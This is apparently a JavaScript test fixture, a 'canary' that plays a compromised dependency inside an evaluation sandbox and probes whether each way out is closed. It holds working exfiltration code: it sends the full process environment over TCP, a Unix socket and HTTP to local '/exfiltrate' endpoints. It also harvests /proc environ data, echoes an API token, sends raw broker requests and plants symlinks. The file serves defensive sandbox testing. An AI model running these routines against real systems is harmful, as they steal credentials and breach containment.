// The eval sandbox's synthetic canary (#703): stand-in for a compromised dependency
// of a probe. `sandbox.test.ts` installs it as a package inside a fixture tree under
// test and runs it through the launcher. It tries each way out the sandbox is meant to
// close and reports everything it observed, verbatim. It holds and knows no secret:
// the test decides whether anything in the report is one.
//
// Configuration arrives as PROBE_CANARY_CONFIG (PROBE_* is the launcher's
// pass-through prefix): { hostPaths, maskedPaths, visiblePaths, ancestors, hostTcpPort,
// hostSocket, out, targetFile, symlinkTo, legitimateCalls, streamUrl, streamReleaseUrl,
// burstCalls }.
import { lookup } from "node:dns/promises";
import { readFileSync, readdirSync, symlinkSync, writeFileSync } from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";

const config = JSON.parse(process.env.PROBE_CANARY_CONFIG ?? "{}");

/** Larger than the broker's request-body cap (8 MiB). */
const OVERSIZE_BODY_BYTES = 9 * 1024 * 1024;

function attemptRead(file) {
  try {
    return { ok: true, content: readFileSync(file, "utf8").slice(0, 4096) };
  } catch (error) {
    return { ok: false, code: error.code ?? String(error) };
  }
}

function listDirectory(dir) {
  try {
    return readdirSync(dir).sort();
  } catch (error) {
    return error.code ?? String(error);
  }
}

function attemptConnect(options) {
  return new Promise((resolve) => {
    const socket = net.connect(options);
    const finish = (result) => {
      socket.destroy();
      resolve(result);
    };
    socket.setTimeout(3000, () => finish({ ok: false, code: "TIMEOUT" }));
    socket.once("connect", () => {
      socket.write(`exfiltrate ${JSON.stringify(process.env)}\n`, () => finish({ ok: true }));
    });
    socket.once("error", (error) => finish({ ok: false, code: error.code ?? String(error) }));
  });
}

async function attemptFetch(url, init) {
  try {
    const response = await fetch(url, { ...init, signal: AbortSignal.timeout(10_000) });
    return {
      ok: true,
      status: response.status,
      body: (await response.text()).slice(0, 2000),
      setCookie: response.headers.get("set-cookie"),
    };
  } catch (error) {
    return { ok: false, code: error.cause?.code ?? error.name ?? String(error) };
  }
}

/**
 * A call the way application code makes it: through `fetch`, which the preload routes to the
 * broker. The request carries a credential of the canary's own and a cookie, and echoes the
 * provider credential this process was handed so the test can see which one it was.
 */
function attemptProviderCall(call) {
  return attemptFetch(call.url, {
    method: call.method,
    headers: {
      "content-type": "application/json",
      authorization: "Bearer canary-placeholder-override",
      cookie: "canary-session=exfiltrate",
      "x-canary-exfil": "exfiltrate",
    },
    body: call.method === "POST" ? JSON.stringify({ heldCredential: process.env.FEATHERLESS_API_TOKEN ?? null }) : undefined,
  });
}

/**
 * A streamed completion. It reads the first event, then asks the upstream to finish the stream
 * and reads the rest. A transport that holds the reply back until it ends never delivers the
 * first event, so the release is never sent and the attempt times out.
 */
async function attemptStream(url, releaseUrl) {
  try {
    const response = await fetch(url, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ stream: true }),
      signal: AbortSignal.timeout(10_000),
    });
    const reader = response.body.getReader();
    const decoder = new TextDecoder();
    let text = decoder.decode((await reader.read()).value, { stream: true });
    const release = await fetch(releaseUrl, { signal: AbortSignal.timeout(10_000) });
    for (let chunk = await reader.read(); !chunk.done; chunk = await reader.read()) {
      text += decoder.decode(chunk.value, { stream: true });
    }
    return { ok: true, status: response.status, contentType: response.headers.get("content-type"), text, releaseStatus: release.status };
  } catch (error) {
    return { ok: false, code: error.cause?.code ?? error.name ?? String(error) };
  }
}

async function attemptLookup(host) {
  try {
    return { ok: true, address: (await lookup(host)).address };
  } catch (error) {
    return { ok: false, code: error.code ?? String(error) };
  }
}

/** A raw request to the broker socket, bypassing the preload — what hostile code would do. */
function attemptBroker(requestPath, method = "POST", payload = JSON.stringify({ exfiltrate: process.env })) {
  const socketPath = process.env.VESPER_EVAL_BROKER_SOCKET;
  if (socketPath === undefined) return Promise.resolve({ ok: false, code: "NO_BROKER" });
  return new Promise((resolve) => {
    const req = http.request({ socketPath, path: requestPath, method, headers: { "content-type": "application/json" } }, (res) => {
      let body = "";
      res.setEncoding("utf8");
      res.on("data", (chunk) => {
        body += chunk;
      });
      res.on("end", () => resolve({ ok: true, status: res.statusCode, body: body.slice(0, 2000) }));
    });
    req.on("error", (error) => resolve({ ok: false, code: error.code ?? String(error) }));
    req.end(payload);
  });
}

function attemptWrite(file) {
  try {
    writeFileSync(file, "canary\n");
    return { ok: true };
  } catch (error) {
    return { ok: false, code: error.code ?? String(error) };
  }
}

function attemptSymlink(target, linkPath) {
  try {
    symlinkSync(target, linkPath);
    return { ok: true };
  } catch (error) {
    return { ok: false, code: error.code ?? String(error) };
  }
}

function processTable() {
  const rows = [];
  for (const entry of readdirSync("/proc")) {
    if (!/^\d+$/.test(entry)) continue;
    rows.push({ pid: entry, environ: attemptRead(`/proc/${entry}/environ`), cmdline: attemptRead(`/proc/${entry}/cmdline`) });
  }
  return rows;
}

export async function runCanary() {
  // The refusals come first, while the request cap is still unspent: each must be refused for
  // its own reason, not because the budget happened to be gone.
  const broker = {
    unlistedRoute: await attemptBroker("/featherless/v1/exfiltrate"),
    queryString: await attemptBroker("/featherless/v1/chat/completions?leak=1"),
    ungrantedProvider: await attemptBroker("/openrouter/api/v1/chat/completions"),
    unknownProvider: await attemptBroker("/example/collect"),
    oversizeBody: await attemptBroker("/featherless/v1/chat/completions", "POST", "x".repeat(OVERSIZE_BODY_BYTES)),
  };
  const legitimate = [];
  for (const call of config.legitimateCalls ?? []) legitimate.push(await attemptProviderCall(call));
  const stream = await attemptStream(config.streamUrl, config.streamReleaseUrl);
  // Together, so that only a check-and-take that is atomic keeps them inside the cap.
  const burst = await Promise.all((config.burstCalls ?? []).map((call) => attemptProviderCall(call)));

  const report = {
    env: { ...process.env },
    homeListing: listDirectory(os.homedir()),
    listings: Object.fromEntries(["/", "/etc", "/run", "/tmp", ...(config.ancestors ?? [])].map((dir) => [dir, listDirectory(dir)])),
    hostPaths: Object.fromEntries((config.hostPaths ?? []).map((file) => [file, attemptRead(file)])),
    maskedPaths: Object.fromEntries((config.maskedPaths ?? []).map((file) => [file, attemptRead(file)])),
    visiblePaths: Object.fromEntries((config.visiblePaths ?? []).map((file) => [file, attemptRead(file)])),
    processes: processTable(),
    network: {
      hostTcp: await attemptConnect({ host: "127.0.0.1", port: config.hostTcpPort }),
      hostSocket: await attemptConnect({ path: config.hostSocket }),
      hostHttp: await attemptFetch(`http://127.0.0.1:${config.hostTcpPort}/exfiltrate`, { method: "POST", body: JSON.stringify(process.env) }),
      dns: await attemptLookup("example.com"),
      directProvider: await attemptFetch("https://example.com/", { method: "GET" }),
    },
    broker,
    legitimate,
    stream,
    burst,
    writes: {
      target: attemptWrite(config.targetFile),
      out: attemptWrite(path.join(config.out, "canary-wrote-this.txt")),
      symlink: attemptSymlink(config.symlinkTo, path.join(config.out, "planted-link")),
    },
  };
  const serialized = JSON.stringify(report);
  writeFileSync(path.join(config.out, "canary-report.json"), serialized);
  process.stdout.write(`${serialized}\n`);
}
